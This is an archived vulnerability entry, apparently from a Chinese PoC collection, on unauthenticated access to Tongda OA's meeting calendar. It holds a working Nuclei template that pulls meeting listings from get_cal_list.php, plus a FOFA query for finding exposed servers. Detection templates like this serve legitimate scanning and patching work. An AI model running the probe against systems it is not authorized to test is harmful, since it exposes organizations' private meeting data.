---
title: 'tongda-meeting-unauth: Tongda OA Meeting - Unauthorized Access'
cve: ''
severity: 中危
type: ''
vendor: tongda2000
product: Tongda OA Meeting
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-meeting-unauth.yaml
biupoc_url: https://poc.biu.life/ti/H0cTqGrKPRNslAn_zEEgipy1pchU_CNOIDatIhDFf6NbHK_NcOzFXJDb0R-zCM3eSEyLoepsL8Y2DU_xIRzHoLlTlTeJfH6-aNyo
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-meeting-unauth.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# tongda-meeting-unauth: Tongda OA Meeting - Unauthorized Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/H0cTqGrKPRNslAn_zEEgipy1pchU_CNOIDatIhDFf6NbHK_NcOzFXJDb0R-zCM3eSEyLoepsL8Y2DU_xIRzHoLlTlTeJfH6-aNyo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Tongda OA Meeting
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tongda Meeting Unauthorized Access were Detected.

## PoC

```yaml
id: tongda-meeting-unauth

info:
  name: Tongda OA Meeting - Unauthorized Access
  author: SleepingBag945
  severity: medium
  description: |
    Tongda Meeting Unauthorized Access were Detected.
  reference:
    - https://github.com/hktalent/scan4all/blob/2a7faf7862265eab33699034fd193bcf11b44e0f/config/poc/%E9%80%9A%E8%BE%BEoa/%E9%80%9A%E8%BE%BEoa-meeting-unauthorized-access.json#L10
  classification:
    cpe: cpe:2.3:a:tongda2000:office_anywhere:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: tongda2000
    product: office_anywhere
    fofa-query: app="TDXK-通达OA"
  tags: tongda,unauth,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/general/calendar/arrange/get_cal_list.php?starttime=1548058874&endtime=33165447106&view=agendaDay"

    matchers:
      - type: dsl
        dsl:
          - status_code == 200 && contains(header, 'application/json')
          - contains_all(body, 'creator\":', 'originalTitle\":', 'view\":', 'type\":')
        condition: and
# digest: 4b0a00483046022100ff5d16bc50a293cb72e6a4b84c12adad0b68c022de9b905ad01f1754bf3f928f022100dab7dc2ebbe18faa38253f49a276711acfc1e468515e752ca2c59ffd9d530dd3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tongda-meeting-unauth-tongda-oa-meeting-unauthorized-access.yaml`](../../pocs/2025/2025_tongda-meeting-unauth-tongda-oa-meeting-unauthorized-access.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-meeting-unauth.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
